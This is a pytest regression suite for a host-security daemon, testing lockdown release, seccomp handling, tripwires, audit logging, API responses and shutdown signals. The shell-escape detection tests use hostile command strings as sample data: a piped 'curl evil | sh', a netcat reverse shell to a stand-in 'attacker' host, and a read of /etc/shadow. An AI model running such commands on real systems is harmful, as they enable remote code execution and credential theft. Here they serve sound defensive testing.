"""
Regression tests for defects found by running the daemon end to end.

Each class pins one defect that the unit suite missed because it only showed
up in a running daemon: seccomp filters installed on the daemon itself,
lockdowns that could never be released, malformed audit calls, CLI replies
truncated at 4 KiB, signals that never stopped the process, and so on.
"""

import ast
import inspect
import json
import os
import shlex
import signal
import socket
import subprocess
import sys
import textwrap
import threading
import time
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import ANY, MagicMock, patch

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO_ROOT))

from daemon.event_logger import EventLogger  # noqa: E402
from daemon.policy_engine import BoundaryMode, MemoryClass, Operator  # noqa: E402
from daemon.state_monitor import (  # noqa: E402
    EnvironmentState,
    HardwareTrust,
    NetworkState,
    SpecialtyNetworkStatus,
    StateMonitor,
)
from daemon.tripwires import LockdownManager, TripwireSystem, ViolationType  # noqa: E402


def make_env(usb_devices=None, hardware_trust=HardwareTrust.HIGH,
             suspicious_processes=None, shell_escapes=0,
             network=NetworkState.OFFLINE) -> EnvironmentState:
    """EnvironmentState with quiet defaults (offline, HIGH trust, nothing suspicious)."""
    return EnvironmentState(
        timestamp="2026-01-01T00:00:00Z",
        network=network,
        hardware_trust=hardware_trust,
        active_interfaces=[],
        interface_types={},
        has_internet=False,
        vpn_active=False,
        dns_available=False,
        specialty_networks=SpecialtyNetworkStatus(
            lora_devices=[], thread_devices=[], wimax_interfaces=[],
            irda_devices=[], ant_plus_devices=[], cellular_alerts=[],
        ),
        dns_security_alerts=[],
        arp_security_alerts=[],
        wifi_security_alerts=[],
        threat_intel_alerts=[],
        file_integrity_alerts=[],
        traffic_anomaly_alerts=[],
        process_security_alerts=[],
        usb_devices=set(usb_devices or ()),
        block_devices=set(),
        camera_available=False,
        mic_available=False,
        tpm_present=True,
        external_model_endpoints=[],
        suspicious_processes=list(suspicious_processes or []),
        shell_escapes_detected=shell_escapes,
        keyboard_active=False,
        screen_unlocked=False,
        last_activity=None,
    )


def read_events(log_path) -> list:
    if not os.path.exists(log_path):  # EventLogger creates the file on first event
        return []
    with open(log_path) as f:
        return [json.loads(line) for line in f if line.strip()]


def own_pids() -> list:
    """This process plus its parent when visible (ppid is 0 for a PID-namespace init)."""
    return [os.getpid()] + ([os.getppid()] if os.getppid() > 0 else [])


# ---------------------------------------------------------------------------
# ProcessEnforcer must never seccomp-filter the daemon itself
# ---------------------------------------------------------------------------

@pytest.mark.security
@pytest.mark.skipif(not sys.platform.startswith('linux'), reason="seccomp is Linux-only")
class TestProcessEnforcerLeavesDaemonUnfiltered:
    """
    Mode changes used to call prctl(PR_SET_SECCOMP) on whichever daemon thread
    ran them, with profiles denying clone/fork/execve (and socket/sendmsg from
    AIRGAP up). The daemon could then no longer run nft/iptables for later mode
    changes (LOCKDOWN included), the API could not send its reply, and the
    state monitor failed every sample with EPERM.
    """

    def test_airgap_enforcement_keeps_exec_and_sockets_working(self):
        child = textwrap.dedent(f'''
            import os, socket, subprocess, sys, tempfile
            sys.path.insert(0, {str(REPO_ROOT)!r})
            from daemon.enforcement.process_enforcer import ProcessEnforcer
            from daemon.policy_engine import BoundaryMode

            enforcer = ProcessEnforcer()
            # Pretend to be a privileged daemon so enforce_mode runs fully.
            enforcer._has_root = True
            enforcer._has_seccomp = True
            enforcer._profile_manager = None
            enforcer.SECCOMP_PROFILE_DIR = tempfile.mkdtemp()

            ok, msg = enforcer.enforce_mode(BoundaryMode.AIRGAP, reason="test")
            seccomp_mode = [l.split()[1] for l in open('/proc/self/status')
                            if l.startswith('Seccomp:')][0]
            subprocess.run(['true'], check=True)                  # clone + execve
            socket.socket(socket.AF_UNIX, socket.SOCK_STREAM).close()
            denied = enforcer.get_active_seccomp_profile()['syscalls'][0]['names']
            print(ok, seccomp_mode, 'execve' in denied, 'socket' in denied)
        ''')
        result = subprocess.run([sys.executable, '-c', child],
                                capture_output=True, text=True, timeout=60)
        assert result.returncode == 0, result.stderr[-2000:]
        assert result.stdout.split()[-4:] == ['True', '0', 'True', 'True'], result.stdout

    def test_open_mode_clears_active_profile(self, tmp_path):
        from daemon.enforcement.process_enforcer import ProcessEnforcer

        enforcer = ProcessEnforcer()
        enforcer._has_root = True
        enforcer._profile_manager = None
        enforcer.SECCOMP_PROFILE_DIR = str(tmp_path)
        with patch('daemon.sandbox.seccomp_filter.SeccompFilter.apply',
                   side_effect=AssertionError("must not seccomp-filter the daemon")):
            enforcer._apply_restricted_mode()
            assert enforcer.get_active_seccomp_profile() is not None
            enforcer._apply_open_mode()
        assert enforcer.get_active_seccomp_profile() is None


# ---------------------------------------------------------------------------
# Leaving LOCKDOWN must actually end the lockdown
# ---------------------------------------------------------------------------

@pytest.fixture
def restore_signal_handlers():
    """BoundaryDaemon() installs SIGINT/SIGTERM handlers; put pytest's back."""
    saved = {sig: signal.getsignal(sig) for sig in (signal.SIGINT, signal.SIGTERM)}
    yield
    for sig, handler in saved.items():
        signal.signal(sig, handler)


@pytest.fixture
def unstarted_daemon(tmp_path, restore_signal_handlers):
    """A constructed (not started) daemon with host enforcement switched off."""
    from daemon.boundary_daemon import BoundaryDaemon

    d = BoundaryDaemon(log_dir=str(tmp_path / 'logs'), initial_mode=BoundaryMode.OPEN,
                       skip_integrity_check=True, dev_mode=True)
    # Never touch the host's firewall/udev/processes/TPM from a unit test.
    d.network_enforcer = None
    d.usb_enforcer = None
    d.process_enforcer = None
    d.tpm_manager = None
    d.state_monitor._current_state = make_env()
    return d


@pytest.mark.integration
class TestLockdownReleasedOnModeExit:
    """
    After any tripwire, check_*_permission kept denying "System in LOCKDOWN
    mode" forever: LockdownManager was never released (it had no token
    verifier and nothing called it), even after a human restored OPEN mode.
    """

    def test_human_exit_restores_decisions(self, unstarted_daemon):
        d = unstarted_daemon
        d.tripwire_system.simulate_violation(
            ViolationType.SUSPICIOUS_PROCESS, "sudo (PID: 4242)", BoundaryMode.OPEN)

        assert d.policy_engine.get_current_mode() == BoundaryMode.LOCKDOWN
        assert d.check_recall_permission(MemoryClass.PUBLIC) == (False, "System in LOCKDOWN mode")
        assert d.get_status()['lockdown']['in_lockdown'] is True

        ok, _ = d.request_mode_change(BoundaryMode.OPEN, Operator.HUMAN, "operator reviewed")
        assert ok

        assert d.check_recall_permission(MemoryClass.PUBLIC)[0] is True
        assert d.check_tool_permission('calculator')[0] is True
        assert d.get_status()['lockdown'] is None
        mode_changes = [e for e in read_events(d.event_logger.log_file_path)
                        if e['event_type'] == 'mode_change' and 'old_mode' in e['metadata']]
        assert mode_changes[-1]['metadata']['lockdown_released'] is True

    def test_system_operator_cannot_release(self, unstarted_daemon):
        d = unstarted_daemon
        d.tripwire_system.simulate_violation(
            ViolationType.SUSPICIOUS_PROCESS, "sudo (PID: 4242)", BoundaryMode.OPEN)

        ok, _ = d.request_mode_change(BoundaryMode.OPEN, Operator.SYSTEM, "automation")
        assert not ok
        assert d.check_recall_permission(MemoryClass.PUBLIC)[0] is False
        assert d.lockdown_manager.is_in_lockdown()

    def test_release_on_mode_exit_only_when_locked(self):
        mgr = LockdownManager()
        assert mgr.release_on_mode_exit("human", "nothing to release") is False
        mgr.trigger_lockdown(SimpleNamespace(
            details="d", violation_type=ViolationType.SUSPICIOUS_PROCESS, violation_id="v1"))
        assert mgr.is_in_lockdown()
        assert mgr.release_on_mode_exit("human", "reviewed") is True
        assert not mgr.is_in_lockdown()


class TestCeremonyOverrides:
    """override_lockdown/force_mode_change did `from policy_engine import
    Operator`, which cannot import inside the package, so a completed ceremony
    always crashed before changing the mode."""

    @staticmethod
    def _daemon(mode):
        d = MagicMock()
        d.policy_engine.get_current_mode.return_value = mode
        d.policy_engine.transition_mode.return_value = (True, "ok")
        d.lockdown_manager.is_in_lockdown.return_value = False
        return d

    def test_override_lockdown_transitions_as_human(self):
        from daemon.integrations import CeremonyManager

        d = self._daemon(BoundaryMode.LOCKDOWN)  # e.g. entered via enforcement failure
        mgr = CeremonyManager(d, cooldown_seconds=0)
        with patch.object(mgr, 'initiate_override', return_value=(True, "ok")):
            ok, _ = mgr.override_lockdown("false alarm")
        assert ok
        d.policy_engine.transition_mode.assert_called_once_with(
            BoundaryMode.RESTRICTED, Operator.HUMAN, ANY)

    def test_force_mode_change_transitions_as_human(self):
        from daemon.integrations import CeremonyManager

        d = self._daemon(BoundaryMode.AIRGAP)
        mgr = CeremonyManager(d, cooldown_seconds=0)
        with patch.object(mgr, 'initiate_override', return_value=(True, "ok")):
            ok, _ = mgr.force_mode_change(BoundaryMode.OPEN, "maintenance")
        assert ok
        d.policy_engine.transition_mode.assert_called_once_with(
            BoundaryMode.OPEN, Operator.HUMAN, ANY)


# ---------------------------------------------------------------------------
# Tripwire semantics
# ---------------------------------------------------------------------------

@pytest.mark.security
class TestTripwireRegressions:
    def test_coldroom_trust_requirement_not_applied_to_lockdown(self):
        """COLDROOM's HIGH-trust rule (mode >= COLDROOM) recorded "Hardware trust
        medium insufficient for LOCKDOWN mode" on every check in LOCKDOWN."""
        tw = TripwireSystem()
        env = make_env(hardware_trust=HardwareTrust.MEDIUM)
        assert tw.check_violations(BoundaryMode.LOCKDOWN, env) is None
        assert tw.get_violation_count() == 0
        violation = tw.check_violations(BoundaryMode.COLDROOM, env)
        assert violation.violation_type == ViolationType.HARDWARE_TRUST_DEGRADED

    def test_real_violations_still_recorded_in_lockdown(self):
        """Evidence keeps being recorded while locked down (existing contract)."""
        tw = TripwireSystem()
        env = make_env(suspicious_processes=["sudo (PID: 1)"])
        violation = tw.check_violations(BoundaryMode.LOCKDOWN, env)
        assert violation.violation_type == ViolationType.SUSPICIOUS_PROCESS

    def test_usb_changes_before_coldroom_do_not_trip(self):
        """The COLDROOM USB baseline was frozen at daemon start."""
        tw = TripwireSystem()
        assert tw.check_violations(BoundaryMode.OPEN, make_env(usb_devices={'keyboard'})) is None
        # Keyboard unplugged and a YubiKey plugged in while still in OPEN mode.
        assert tw.check_violations(BoundaryMode.OPEN, make_env(usb_devices={'yubikey'})) is None
        # Entering COLDROOM with that set is not a COLDROOM USB event...
        assert tw.check_violations(BoundaryMode.COLDROOM, make_env(usb_devices={'yubikey'})) is None
        # ...but a device inserted while in COLDROOM is.
        violation = tw.check_violations(BoundaryMode.COLDROOM,
                                        make_env(usb_devices={'yubikey', 'flash-drive'}))
        assert violation is not None
        assert violation.violation_type == ViolationType.USB_IN_COLDROOM

    def test_tripwire_audit_events_are_written(self, tmp_path):
        """trigger_violation/lock logged with an unsupported `data=` kwarg."""
        log = EventLogger(str(tmp_path / 'chain.log'))
        tw = TripwireSystem(event_logger=log)
        tw.trigger_violation(ViolationType.CLOCK_MANIPULATION, "clock jumped 3600s",
                             BoundaryMode.TRUSTED, environment_snapshot={})
        for _ in range(3):
            tw.disable("not-the-token")
        types = [e['event_type'] for e in read_events(log.log_file_path)]
        assert types.count('tripwire') == 1
        assert 'violation' in types  # tripwire_locked after 3 failed attempts
        assert tw.is_locked()


# ---------------------------------------------------------------------------
# Suspicious-process sensing
# ---------------------------------------------------------------------------

@pytest.mark.security
class TestShellEscapeDetection:
    @pytest.mark.parametrize("argv", [
        ['bash', '-c', 'curl evil | sh'],
        ['/bin/sh', '-c', 'id'],
        ['bash', '-lc', 'id'],
        ['sh', '-ec', 'id'],
        ['bash', '-o', 'pipefail', '-c', 'id'],
        ['/usr/bin/zsh', '--norc', '-c', 'id'],
    ])
    def test_inline_shell_commands_count(self, argv):
        assert StateMonitor._is_shell_command_invocation(argv)

    @pytest.mark.parametrize("argv", [
        ['/usr/libexec/gnome-session-binary'],   # 'exec' substring
        ['/usr/libexec/polkitd', '--no-debug'],
        ['python3', '-c', 'exec("1")'],          # not a shell
        ['-bash'],                                # interactive login shell
        ['bash', 'script.sh', '-c'],              # -c belongs to the script
        ['sh'],
        [],
    ])
    def test_ordinary_processes_do_not_count(self, argv):
        assert not StateMonitor._is_shell_command_invocation(argv)

    def test_own_lineage_is_not_suspicious(self):
        """`sudo python run_daemon.py` locked down instantly: the daemon flagged its own sudo parent."""
        def proc(pid, name, cmdline):
            return SimpleNamespace(pid=pid, info={'name': name, 'cmdline': cmdline})

        launcher = own_pids()[-1]  # the sudo/shell that started us (or ourselves)
        procs = [
            proc(launcher, 'sudo', ['sudo', 'bash', '-c', 'python run_daemon.py']),
            proc(os.getpid(), 'sudo', ['sudo', 'bash', '-c', 'python run_daemon.py']),
            proc(999_999, 'sudo', ['sudo', 'cat', '/etc/shadow']),
            proc(999_998, 'bash', ['bash', '-c', 'nc -e /bin/sh attacker 4444']),
        ]
        monitor = StateMonitor.__new__(StateMonitor)
        with patch('daemon.state_monitor.psutil.process_iter', return_value=procs):
            result = StateMonitor._check_software(monitor)
        assert result['suspicious_processes'] == ['sudo (PID: 999999)']
        assert result['shell_escapes'] == 1


# ---------------------------------------------------------------------------
# LOCKDOWN process termination
# ---------------------------------------------------------------------------

@pytest.mark.security
class TestProcessTerminatorRegressions:
    def test_daemon_and_ancestors_are_essential(self):
        from daemon.enforcement.secure_process_termination import (
            ProcessInfo, SecureProcessTerminator,
        )
        term = SecureProcessTerminator()
        for pid in own_pids():
            info = ProcessInfo.from_pid(pid) or ProcessInfo(pid=pid, name='x')
            essential, reason = term.is_essential_process(info)
            assert essential, pid
            assert 'Boundary daemon' in reason

    def test_unrelated_child_is_not_protected(self):
        from daemon.enforcement.secure_process_termination import (
            ProcessInfo, SecureProcessTerminator,
        )
        child = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(30)'])
        try:
            info = ProcessInfo(pid=child.pid, name='python3', exe_path='/tmp/x', uid=12345,
                               ppid=os.getpid())
            assert SecureProcessTerminator().is_essential_process(info)[0] is False
        finally:
            child.kill()
            child.wait()

    def test_termination_is_audit_logged(self, tmp_path):
        """_record_attempt passed `data=` and a str type: TypeError aborted LOCKDOWN enforcement."""
        from datetime import datetime
        from daemon.enforcement.secure_process_termination import (
            SecureProcessTerminator, TerminationAttempt, TerminationReason, TerminationResult,
        )
        log = EventLogger(str(tmp_path / 'chain.log'))
        term = SecureProcessTerminator(event_logger=log)
        term._record_attempt(TerminationAttempt(
            pid=4242, process_info=None, reason=TerminationReason.SECURITY_THREAT,
            result=TerminationResult.SUCCESS, timestamp=datetime.utcnow()))
        (event,) = read_events(log.log_file_path)
        assert event['event_type'] == 'enforcement'
        assert event['metadata']['action'] == 'process_termination'
        assert event['metadata']['pid'] == 4242


# ---------------------------------------------------------------------------
# Every log_event() call must match EventLogger.log_event()
# ---------------------------------------------------------------------------

class TestLogEventCallSignatures:
    """~25 call sites passed `data=`, string event types, or no details. Most
    swallowed the TypeError (the audit event was silently lost); others let it
    escape and broke the caller (rate limiting, PII lockout, DNS/ARP blocking,
    LOCKDOWN process termination)."""

    # Files defining their own log_event() with a different signature
    OWN_LOG_EVENT = {'daemon/redundant_event_logger.py', 'daemon/storage/append_only.py'}

    def test_all_calls_match_signature(self):
        params = inspect.signature(EventLogger.log_event).parameters
        allowed = set(params) - {'self'}
        problems = []
        for root in ('daemon', 'api'):
            for path in sorted((REPO_ROOT / root).rglob('*.py')):
                rel = path.relative_to(REPO_ROOT).as_posix()
                for node in ast.walk(ast.parse(path.read_text(), filename=rel)):
                    if not (isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute)
                            and node.func.attr == 'log_event'):
                        continue
                    receiver = ast.unparse(node.func.value)
                    if rel in self.OWN_LOG_EVENT and receiver == 'self':
                        continue
                    kwargs = {k.arg for k in node.keywords if k.arg}
                    event_type = next((k.value for k in node.keywords if k.arg == 'event_type'),
                                      node.args[0] if node.args else None)
                    if kwargs - allowed:
                        problems.append(f"{rel}:{node.lineno} unknown kwargs {sorted(kwargs - allowed)}")
                    if isinstance(event_type, ast.Constant):
                        problems.append(f"{rel}:{node.lineno} event_type must be an EventType")
                    if 'details' not in kwargs and len(node.args) < 2:
                        problems.append(f"{rel}:{node.lineno} missing details")
        assert not problems, "\n".join(problems)


# ---------------------------------------------------------------------------
# API server and client
# ---------------------------------------------------------------------------

class TestAPIClientReadsWholeResponse:
    """The client read one 4096-byte chunk: `boundaryctl status` failed during
    LOCKDOWN and `boundaryctl events` printed "No events found"."""

    def test_large_chunked_response(self, tmp_path):
        from api.boundary_api import BoundaryAPIClient

        sock_path = str(tmp_path / 'api.sock')
        payload = json.dumps({'success': True, 'events': [{'details': 'x' * 500}] * 400}).encode()
        server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        server.bind(sock_path)
        server.listen(1)

        def serve():
            conn, _ = server.accept()
            conn.recv(65536)
            for i in range(0, len(payload), 3000):  # several writes, like a busy server
                conn.sendall(payload[i:i + 3000])
                time.sleep(0.001)
            conn.close()

        t = threading.Thread(target=serve, daemon=True)
        t.start()
        try:
            events = BoundaryAPIClient(socket_path=sock_path, token='t').get_events(count=400)
        finally:
            t.join(5)
            server.close()
        assert len(payload) > 100_000
        assert len(events) == 400


@pytest.fixture
def api_server(tmp_path):
    from api.boundary_api import BoundaryAPIServer

    daemon = SimpleNamespace(event_logger=EventLogger(str(tmp_path / 'chain.log')))
    server = BoundaryAPIServer(daemon=daemon, socket_path=str(tmp_path / 'api' / 'api.sock'),
                               token_file=str(tmp_path / 'tokens.json'))
    return server, daemon


class TestAPIServerRegressions:
    def test_verify_log_checks_signatures(self, api_server):
        """verify_log ran the unkeyed hash chain only, so a re-linked forged log passed."""
        server, daemon = api_server
        daemon.verify_log_integrity = lambda: (
            False, "Signature verification failed: Invalid signature for event e1 at line 6")
        daemon.event_logger.verify_chain = lambda: (True, None)  # forger re-linked the chain
        response = server._handle_verify_log()
        assert response['valid'] is False
        assert 'Signature verification failed' in response['error']

    def test_state_changing_requests_are_audited(self, api_server):
        server, daemon = api_server
        daemon.request_mode_change = lambda mode, operator, reason: (True, "ok")
        token, _ = server.token_manager.create_token(name='ops', capabilities={'admin'})

        before = len(read_events(daemon.event_logger.log_file_path))
        server._process_request({'command': 'get_events', 'token': token, 'params': {'count': 5}})
        assert len(read_events(daemon.event_logger.log_file_path)) == before  # reads: not audited

        response = server._process_request(
            {'command': 'set_mode', 'token': token, 'params': {'mode': 'restricted'}})
        assert response['success'] is True
        audit = [e for e in read_events(daemon.event_logger.log_file_path)
                 if e['event_type'] == 'api_request']
        assert len(audit) == 1
        assert audit[0]['metadata']['command'] == 'set_mode'
        assert audit[0]['metadata']['token_name'] == 'ops'
        assert audit[0]['metadata']['success'] is True

    def test_request_that_crashes_is_still_audited(self, api_server):
        server, daemon = api_server
        # TypeError is not caught by _handle_set_mode, so the request handler raises
        daemon.request_mode_change = MagicMock(side_effect=TypeError("boom"))
        token, _ = server.token_manager.create_token(name='ops', capabilities={'admin'})
        with pytest.raises(TypeError):
            server._process_request(
                {'command': 'set_mode', 'token': token, 'params': {'mode': 'airgap'}})
        audit = [e for e in read_events(daemon.event_logger.log_file_path)
                 if e['event_type'] == 'api_request']
        assert [a['metadata']['success'] for a in audit] == [False]


# ---------------------------------------------------------------------------
# Process lifecycle: signals, systemd, shutdown latency
# ---------------------------------------------------------------------------

class TestMainHonorsShutdownSignals:
    """SIGINT/SIGTERM only set _shutdown_requested while main() looped on
    `while True: sleep(1)`, so neither Ctrl+C nor `systemctl stop` stopped
    `python -m daemon` / the boundary-daemon entry point."""

    def test_main_stops_daemon_when_signal_flag_set(self, tmp_path, monkeypatch):
        import daemon.boundary_daemon as bd

        calls = []

        class FakeDaemon:
            def __init__(self, **kwargs):
                self._shutdown_requested = False

            def start(self):
                calls.append('start')
                # What _signal_handler does when SIGTERM arrives.
                threading.Timer(0.2, setattr, (self, '_shutdown_requested', True)).start()

            def stop(self):
                calls.append('stop')

        monkeypatch.setattr(bd, 'BoundaryDaemon', FakeDaemon)
        monkeypatch.setattr(sys, 'argv', ['boundary-daemon', '--dev-mode',
                                          '--log-dir', str(tmp_path)])
        runner = threading.Thread(target=bd.main, daemon=True)
        runner.start()
        runner.join(10)
        assert not runner.is_alive(), "main() ignored the shutdown request"
        assert calls == ['start', 'stop']


class TestSystemdIntegration:
    def test_sd_notify_sends_datagram(self, tmp_path, monkeypatch):
        from daemon.boundary_daemon import _sd_notify

        path = str(tmp_path / 'notify.sock')
        listener = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        listener.bind(path)
        listener.settimeout(5)
        try:
            monkeypatch.setenv('NOTIFY_SOCKET', path)
            assert _sd_notify("READY=1") is True
            assert listener.recv(64) == b"READY=1"
        finally:
            listener.close()

    def test_sd_notify_is_noop_outside_systemd(self, monkeypatch):
        from daemon.boundary_daemon import _sd_notify

        monkeypatch.delenv('NOTIFY_SOCKET', raising=False)
        assert _sd_notify("READY=1") is False

    @pytest.mark.parametrize("unit", ['systemd/boundary-daemon.service',
                                      'config/boundary-daemon.service'])
    def test_unit_execstart_is_accepted_by_the_daemon(self, unit):
        """ExecStart passed --config/--enforcement-config (argparse exit 2) or ran
        boundary_daemon.py as a script (relative-import failure): crash loops."""
        from daemon.boundary_daemon import build_arg_parser

        text = (REPO_ROOT / unit).read_text().replace('\\\n', ' ')
        (line,) = [ln for ln in text.splitlines() if ln.startswith('ExecStart=')]
        argv = shlex.split(line[len('ExecStart='):])
        assert '-m' in argv, f"{unit}: must run the daemon as a module (-m)"
        module = argv[argv.index('-m') + 1]
        assert module in ('daemon', 'daemon.boundary_daemon')
        build_arg_parser().parse_args(argv[argv.index('-m') + 2:])  # SystemExit on bad flags


class TestPromptShutdown:
    """stop() took 27-41s (each monitor join waited out a sleeping loop's 5s
    timeout), longer than the unit's TimeoutStopSec=30."""

    def test_sleep_unless_stopped(self):
        from daemon.utils.sleep import sleep_unless_stopped

        stop = threading.Event()
        t0 = time.monotonic()
        assert sleep_unless_stopped(stop, 0.3) is False
        assert time.monotonic() - t0 >= 0.29
        threading.Timer(0.1, stop.set).start()
        t0 = time.monotonic()
        assert sleep_unless_stopped(stop, 30) is True
        assert time.monotonic() - t0 < 2

    @pytest.mark.parametrize("factory", [
        'health', 'queue', 'memory', 'resource', 'clock', 'network_attestor',
        'redundant_logger',
    ])
    def test_monitor_stop_is_prompt(self, factory, tmp_path):
        from daemon.health_monitor import HealthMonitor
        from daemon.memory_monitor import MemoryMonitor
        from daemon.queue_monitor import QueueMonitor
        from daemon.redundant_event_logger import create_redundant_logger
        from daemon.resource_monitor import ResourceMonitor
        from daemon.security.clock_monitor import ClockMonitor
        from daemon.security.network_attestation import NetworkAttestor

        if factory == 'redundant_logger':
            obj = create_redundant_logger(log_dir=str(tmp_path), enable_syslog=False)
            start, stop = obj.start_health_monitoring, obj.stop_health_monitoring
        else:
            obj = {'health': HealthMonitor, 'queue': QueueMonitor, 'memory': MemoryMonitor,
                   'resource': ResourceMonitor, 'clock': ClockMonitor,
                   'network_attestor': NetworkAttestor}[factory]()
            start, stop = obj.start, obj.stop
        start()
        time.sleep(0.3)  # let the loop reach its sleep
        t0 = time.monotonic()
        stop()
        assert time.monotonic() - t0 < 2.0


# ---------------------------------------------------------------------------
# Production integrity manifest tooling
# ---------------------------------------------------------------------------

class TestIntegrityManifestCreation:
    def test_create_with_relative_manifest_path(self, tmp_path, monkeypatch):
        """`daemon_integrity create --manifest config/manifest.json` raised "Path
        traversal detected": the only documented way to make the signed manifest
        that production startup requires."""
        from daemon.security.daemon_integrity import DaemonIntegrityProtector, IntegrityConfig

        monkeypatch.chdir(tmp_path)
        (tmp_path / 'daemon').mkdir()
        (tmp_path / 'daemon' / 'core.py').write_text('x = 1\n')
        assert DaemonIntegrityProtector.generate_signing_key('config/signing.key')
        protector = DaemonIntegrityProtector(
            config=IntegrityConfig(manifest_path='config/manifest.json',
                                   signing_key_path='config/signing.key'),
            daemon_root=str(tmp_path / 'daemon'),
        )
        protector.create_manifest('test')
        protector.save_manifest()
        assert (tmp_path / 'config' / 'manifest.json').exists()


# ---------------------------------------------------------------------------
# Starting on Windows (found by running the daemon with Windows Python)
# ---------------------------------------------------------------------------

def run_python(code: str) -> subprocess.CompletedProcess:
    """Run a snippet in a fresh interpreter started from the repository root."""
    return subprocess.run([sys.executable, '-c', textwrap.dedent(code)], cwd=str(REPO_ROOT),
                          capture_output=True, text=True, timeout=120)


class TestWindowsStartup:
    def test_package_imports_without_sigkill(self):
        """Windows has no signal.SIGKILL. cgroups.py used it as a default argument,
        which is evaluated on import, so `python -m daemon` died with AttributeError
        before doing anything."""
        result = run_python('''
            import signal
            del signal.SIGKILL
            import daemon.sandbox.cgroups
        ''')
        assert result.returncode == 0, result.stderr

    def test_cgroup_processes_are_still_killed_with_sigkill(self, tmp_path):
        from daemon.sandbox.cgroups import CgroupManager

        manager = CgroupManager.__new__(CgroupManager)
        with patch.object(CgroupManager, 'get_processes', return_value=[4242]), \
                patch('daemon.sandbox.cgroups.os.kill') as kill:
            manager._kill_processes(tmp_path)
        kill.assert_called_once_with(4242, signal.SIGKILL)

    def test_api_server_loads_when_started_as_a_script(self):
        """boundary_daemon did `import importlib` and then used importlib.util, which
        exists only if something else imported it. `python -m` does; `python
        run_daemon.py` on Python 3.13 does not, so the daemon logged "API server
        module loading failed" and ran with no API for boundaryctl or the dashboard
        to connect to."""
        result = run_python('''
            import daemon.boundary_daemon as bd
            server_class, available = bd._load_api_server_module()
            assert available and server_class is not None, "API server module did not load"
        ''')
        assert result.returncode == 0, result.stderr

    def test_ctrl_break_requests_an_orderly_shutdown(self, tmp_path, monkeypatch):
        """Ctrl+Break is the only console signal one Windows process can send to
        another, and it is how the launcher behind run.bat stops the daemon.
        Unhandled, it killed the daemon without running stop()."""
        import daemon.boundary_daemon as bd

        registered = {}
        monkeypatch.setattr(signal, 'SIGBREAK', 21, raising=False)  # its value on Windows
        monkeypatch.setattr(signal, 'signal', lambda sig, handler: registered.__setitem__(sig, handler))
        d = bd.BoundaryDaemon(log_dir=str(tmp_path / 'logs'), initial_mode=BoundaryMode.OPEN,
                              skip_integrity_check=True, dev_mode=True)

        assert registered[21] == d._signal_handler
        d._shutdown_requested = False
        registered[21](21, None)
        assert d._shutdown_requested is True
